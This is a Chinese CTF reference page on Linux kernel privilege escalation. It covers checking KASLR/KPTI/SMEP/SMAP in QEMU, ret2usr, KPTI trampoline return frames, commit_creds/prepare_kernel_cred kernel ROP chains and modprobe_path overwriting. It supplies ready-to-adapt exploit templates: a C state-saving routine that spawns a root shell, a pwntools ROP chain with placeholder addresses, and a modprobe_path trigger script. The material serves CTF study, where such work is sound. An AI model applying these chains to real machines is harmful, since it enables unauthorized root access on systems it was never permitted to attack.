---
id: kernel-lpe-ret2usr-kpti-smep
title: "内核 LPE：QEMU 保护项、ret2usr、KPTI trampoline 与 modprobe_path"
category: 02-Pwn
subcategory: kernel
summary: "核对 KASLR/KPTI/SMEP/SMAP，构造提权链与 modprobe_path 利用。"
glibc_versions: ["any"]
arch: [amd64]
platform: [linux]
primitives: [kernel-stack-overflow, rip-control, arbitrary-write]
provides: [kernel-code-execution, root]
mitigations_bypass: [kaslr, kpti, smep, smap, fgkaslr]
reliability: medium
verified_on: []
tags: [linux-kernel, ret2usr, kpti, kpti-trampoline, smep, smap, commit_creds, prepare_kernel_cred, modprobe_path, qemu, kaslr, fgkaslr]
sources:
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/kernel.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/kernel-bypass.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/kernel-mode/exploitation/rop/ret2usr.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/kernel-mode/defense/isolation/user-kernel/kpti.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

内核题先读启动脚本，再读内核配置和运行时状态；保护项决定可走 ret2usr、kROP 还是数据写（如 `modprobe_path`）。QEMU 启动参数不是万能证据：还要确认内核编译选项、CPU 模型是否实际向 guest 暴露 SMEP/SMAP，以及目标内核是否为 KPTI/FGKASLR 构建。

| 保护/配置 | 检查方式 | 对利用的硬约束 |
|---|---|---|
| KASLR | `-append` 是否含 `nokaslr`；`.config` 的 `CONFIG_RANDOMIZE_BASE`；运行时 `dmesg`、`/proc/kallsyms` | 未关闭时符号地址需加 slide；符号泄露/旁路失效会崩 |
| FGKASLR | `CONFIG_FG_KASLR`；`readelf -S vmlinux` 是否函数级细粒度分区；启动日志 | 函数可能独立随机化；优先用未随机化 `.text` 早期 gadget、相对表项或先解决地址问题 |
| KPTI | 启动脚本 `pti=1`/`nopti`；`CONFIG_PAGE_TABLE_ISOLATION`；`cat /sys/devices/system/cpu/vulnerabilities/meltdown`；dmesg | 开启时用户页在内核页表中 NX，且返回用户态需切 CR3；不能直接 `swapgs; iretq` |
| SMEP | QEMU `-cpu ...,+smep`；guest `/proc/cpuinfo` 的 `smep`；CR4 位 20（GDB） | 开启时 ring0 不能取下一条指令到用户页，ret2usr 失效 |
| SMAP | `-cpu ...,+smap`；guest `/proc/cpuinfo`；CR4 位 21 | 开启时内核态访问用户数据需 AC 标志；用户代码/数据路径失效；内核 ROP 要读写用户内存时需 `stac/clac` 或改用内核内存 |
| 模块自动加载 | `CONFIG_MODULES`；`/proc/sys/kernel/modprobe` 是否可读/存在 | `modprobe_path` 提权依赖找不到 binfmt 时触发 `request_module` |
| STATIC_USERMODEHELPER | `CONFIG_STATIC_USERMODEHELPER` 及其路径；反汇编 `call_usermodehelper_setup` | 开启后忽略 `modprobe_path`，覆盖它不会执行脚本 |
| 符号导出 | `CONFIG_KALLSYMS_ALL`、`kptr_restrict`、`dmesg_restrict` | 决定 `commit_creds`/`modprobe_path` 是否可见；符号地址均需从目标 `vmlinux`/运行时获取 |
| 栈保护/oops | 内核模块的 `-fstack-protector`；启动 `oops=panic` | 栈溢出可能受内核 Canary 限制；panic 会让失败尝试直接重启 |

常见 QEMU-x86_64 调试启动（仅示意，实际参数以题目脚本为准）：

```bash
qemu-system-x86_64 \
  -kernel ./bzImage -initrd ./rootfs.cpio \
  -nographic -monitor none -m 256M -no-reboot \
  -cpu kvm64,+smep,+smap \
  -append "console=ttyS0 kaslr pti=1 oops=panic panic=1" \
  -s
# 调试时可临时改为 -cpu kvm64,-smep,-smap 并 append "nokaslr nopti"；
# 这只能用于定位问题，不能据此推断原题保护关闭
gdb -q ./vmlinux -ex 'target remote :1234'
```

符号与保护检查常用命令：

```bash
grep -E 'CONFIG_(RANDOMIZE_BASE|PAGE_TABLE_ISOLATION|X86_SMAP|X86_SMEP|MODULES|STATIC_USERMODEHELPER|KALLSYMS)' .config 2>/dev/null
grep -E ' smep| smap' /proc/cpuinfo
cat /proc/sys/kernel/kptr_restrict /proc/sys/kernel/dmesg_restrict
nm -n vmlinux | grep -E ' (commit_creds|prepare_kernel_cred|modprobe_path|swapgs_restore_regs_and_return_to_usermode)$'
./scripts/extract-vmlinux ./bzImage > vmlinux   # 用内核源码 scripts/extract-vmlinux
```

**ret2usr 的适用条件**：仅当目标没有 SMEP、没有 KPTI（或 KPTI 被禁用且用户页在内核页表可执行）且没有阻止用户页数据访问的 SMAP 等机制时，内核态才能直接执行用户地址上的函数。KPTI 即使在无 SMEP 的 CPU 上也把内核态下用户页标为 NX；SMEP 则直接阻止 ring0 从用户页取指。此时典型链是内核栈溢出控制 RIP → 用户态函数在 ring0 调用 `commit_creds(prepare_kernel_cred(0))` → 用 `swapgs; iretq` 返回用户态。现代 CTF 内核通常已同时启用 SMEP/SMAP/KPTI，ret2usr 主要用于旧内核或明确关闭保护的调试环境。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

**地址来源**：`commit_creds`、`prepare_kernel_cred`、`modprobe_path` 与 trampoline 地址都不能跨内核构建复用。用题目 `vmlinux`、`System.map`、`/proc/kallsyms`（若允许）或对 `bzImage` 解压得到符号。KASLR 开启时，所有内核符号需加同一个 slide；FGKASLR 下部分函数又有独立偏移，先确认配置，利用信息泄露或 `__ksymtab` 相对项解决。内核 ROP gadget 用 `ROPgadget --binary vmlinux --depth ...` 或 `ropr` 搜索，并在 GDB 反汇编确认字节序列。

**ret2usr 的权限与返回**：用户态函数在 ring0 执行时仍用内核 CS；它可以把内核函数指针强制转换成普通 C 函数指针调用，但必须注意 GCC 生成的栈/SSE 指令、SMAP 对用户栈的访问以及中断状态。提权后不能 `return` 回普通用户调用栈，必须显式恢复用户段寄存器、rflags、rsp、rip：保存 `cs/ss/rsp/rflags`，提权后构造 `swapgs; iretq`（无 KPTI）或使用下面的 trampoline（有 KPTI）。用户函数地址如由 KASLR 之外的用户空间映射提供，需要确认入口页可执行、映射不是高位、且不会被内核页表隔离屏蔽。

**KPTI trampoline 的精确入口**：内核文本中的 `swapgs_restore_regs_and_return_to_usermode` 是一段入口代码，不是单一固定偏移的 gadget。它先执行 `POP_REGS`（恢复除 rdi 外的寄存器），然后执行 `mov %rsp,%rdi`，把栈上剩余的用户返回 frame 拷贝到 trampoline stack，切换用户 CR3，再 `swapgs; iretq`。常见做法是跳到 **POP_REGS 之后、`mov %rsp,%rdi` 之前**，这样 ROP 栈上直接布置：

```text
[user_rdi (8)] [orig_ax/占位 (8)] [RIP] [CS] [RFLAGS] [RSP] [SS]
   0x00            0x08             0x10   0x18  0x20    0x28  0x30
```

也就是许多模板里的“2 个 dummy qword + 5 个 iret 帧值（RIP/CS/RFLAGS/RSP/SS）”。但对不同内核版本，POP_REGS 的起始偏移、是否还有额外栈调整、`mov %rsp,%rdi` 的位置都不同；不要固定复制 `dummy+22`。用 GDB 反汇编目标符号，找到“最后一条 POP_REGS 之后、`mov %rsp,%rdi` 之前”的地址，再按该入口实际读取的栈槽布局链。若跳到更早的 POP_REGS 起点，则必须补上所有被 pop 的寄存器值；若跳到 `mov %rsp,%rdi` 之后，则栈布局和寄存器要求又不同。

**commit_creds 链**：典型 kROP 为 `pop rdi; ret` → `0` → `prepare_kernel_cred` → 把返回的 cred 传给 `commit_creds`。二者之间需要 `mov rdi, rax; ...; ret`（或等价）gadget；若不存在可先找 `pop rdi` 两次、把 `prepare_kernel_cred` 返回值保存在可控内存，或直接使用允许的 `commit_creds(&init_cred)` 路线（地址与调用约定需目标内核确认）。`prepare_kernel_cred(0)` 在内核版本上的行为和可传入参数需按目标源码/反汇编确认；链完成后必须通过 trampoline 返回用户态，不能只 `ret` 到用户 RIP。链中若经过内核的 `movaps`/栈对齐敏感函数，也按目标 ABI 处理对齐。

**modprobe_path 路线**：`modprobe_path` 是内核全局可写字符数组（默认 `/sbin/modprobe`；路径长度受数组容量限制）。通过任意写/内核 ROP 把它改成可执行脚本路径（例如 `/tmp/x`，且不要超过数组容量），再执行一个内容为未知二进制格式的文件；当 `search_binary_handler` 无 handler 匹配且模块加载启用时，内核会调用 `call_modprobe`，以 root 运行 `modprobe_path`。要求：`CONFIG_MODULES=y`、`CONFIG_STATIC_USERMODEHELPER=n`、目标 rootfs 中脚本可执行且路径可达、之后能读取提权结果。`modprobe_path` 地址若不在 `/proc/kallsyms` 中，可由 `vmlinux` 符号或 `call_modprobe` 的引用/调试定位；不要使用别的内核构建中的地址。若开启 STATIC_USERMODEHELPER，该路线无效，应转向其他内核写原语（例如 cred 或函数指针，按具体版本分析）。

**KPTI 与 ret2usr 的边界**：SMEP 是硬件执行阻断，SMAP 是硬件数据访问阻断，KPTI 是页表隔离；三者影响不同，不能以“没开 SMEP”就断言 ret2usr 可行。至少同时确认 KPTI 状态与 `CR4.SMEP/SMAP`。某些 QEMU 的 `-cpu` 参数、内核配置或 `pti=off` 会改变实际状态；以 guest 内证据为准。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**保存用户态返回现场（C，放在触发漏洞前）**：

```c
static unsigned long user_cs, user_ss, user_sp, user_rflags;
static void save_state(void) {
    unsigned short cs, ss;
    asm volatile("mov %%cs, %0; mov %%ss, %1" : "=r"(cs), "=r"(ss));
    user_cs = cs; user_ss = ss;
    asm volatile("mov %%rsp, %0; pushfq; pop %1"
                 : "=r"(user_sp), "=r"(user_rflags) :: "memory");
}
static void win(void) { if (getuid() == 0) system("/bin/sh"); }
```

**kROP 链模板（地址全部来自目标 vmlinux + 运行时 slide；切勿写死）**：

```python
from pwn import *
context.arch = "amd64"
# 这些是占位变量，需由目标符号/反汇编填入
KASLR = 0
pop_rdi = 0xffffffff81000000 + KASLR   # 例：pop rdi; ret
prepare_kernel_cred = 0xffffffff81000000 + KASLR
mov_rdi_rax = 0xffffffff81000000 + KASLR  # 例：mov rdi, rax; ...; ret
commit_creds = 0xffffffff81000000 + KASLR
KPTI_TRAMPOLINE = 0xffffffff81000000 + KASLR  # 符号+目标入口，必须反汇编确认
user_rip = 0x401000                            # win/save_state 后返回的用户函数
user_cs, user_ss, user_sp, user_rflags = 0x33, 0x2b, 0x7fffffffe000, 0x202

chain = flat([
    pop_rdi, 0,
    prepare_kernel_cred,
    mov_rdi_rax,
    commit_creds,
    KPTI_TRAMPOLINE,   # 从 POP_REGS 之后、mov %rsp,%rdi 之前进入
    0,                 # user_rdi / dummy
    0,                 # orig_ax / dummy
    user_rip, user_cs, user_rflags, user_sp, user_ss,
])
# 再把 chain 通过模块栈溢出写到内核返回地址；偏移与 canary 由目标模块实测
```

**modprobe_path 提权脚本与触发（在 guest 内执行；先用 AAW/ROP 覆盖路径）**：

```c
/* 假设已把 modprobe_path 改为 "/tmp/x"；payload 脚本由 root 执行 */
/* /tmp/x: #!/bin/sh\nchmod 777 /flag\n */
int fd = open("/tmp/bad", O_WRONLY | O_CREAT | O_TRUNC, 0777);
write(fd, "\xff\xff\xff\xff", 4);
close(fd);
system("chmod +x /tmp/bad; /tmp/bad");  // 没有合法 handler，触发 request_module
```

**GDB 核对保护与 trampoline 入口**：

```gdb
# 加载题目 vmlinux 符号后
target remote :1234
p/x $cr4                         # bit20=SMEP, bit21=SMAP
x/30i swapgs_restore_regs_and_return_to_usermode
# 找到 POP_REGS 结束、mov %rsp,%rdi 开始之间的入口地址；
# 断在候选入口，观察 RSP 是否指向上面布局的 user_rdi 槽
x/8gx $rsp
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| 开启 SMEP/SMAP 后 ret2usr 立刻 fault | CPU 拒绝 ring0 执行/访问用户页；KPTI 还把用户页标为不可执行 | 先读 guest `CR4`/`/proc/cpuinfo`/KPTI 状态；ret2usr 只能在保护关闭的项目使用，否则改走内核 ROP 或数据写 |
| kROP 到 `commit_creds` 前后崩或 uid 未变 | `prepare_kernel_cred` 返回值未正确放入 rdi；符号地址未加 slide/FGKASLR 偏移；gadget 被裁剪 | GDB 断在 `prepare_kernel_cred` 返回处看 `$rax`，断在 `commit_creds` 看 `$rdi`；用目标 vmlinux 重新找 gadget 与符号并核对 KASLR slide |
| 返回用户态时 panic/SIGSEGV（非 shell 正常退出） | 直接 `swapgs; iretq` 未切用户页表；trampoline 入口偏移照抄别的内核；栈上 frame 布局缺少 dummy/字段顺序不对 | 目标内核反汇编 `swapgs_restore_regs_and_return_to_usermode`，确认进入点与 `POP_REGS` 后布局；核对 `[user_rdi,orig_ax,RIP,CS,RFLAGS,RSP,SS]` 和 16 字节对齐 |
| 覆盖 `modprobe_path` 后无反应 | `CONFIG_STATIC_USERMODEHELPER=y` 使路径被忽略；`CONFIG_MODULES=n`；脚本不可执行/路径错；触发文件没有未知 binfmt | 检查 `.config` 和 `call_usermodehelper_setup` 反汇编；换用绝对可执行路径与合法 shebang；用 `\xff\xff\xff\xff` 文件触发并开启 dmesg 观察 `request_module` |
| 本地调试成功、题目启动失败 | 调试时用了 `nokaslr nopti`/`-cpu,-smep,-smap`，实际题目恢复 KASLR/KPTI/SMEP；或 QEMU 启动脚本不同 | 把完整启动参数和配置带入最终测试；逐项打开保护验证，分别准备 KASLR 泄露与 trampoline 路径 |
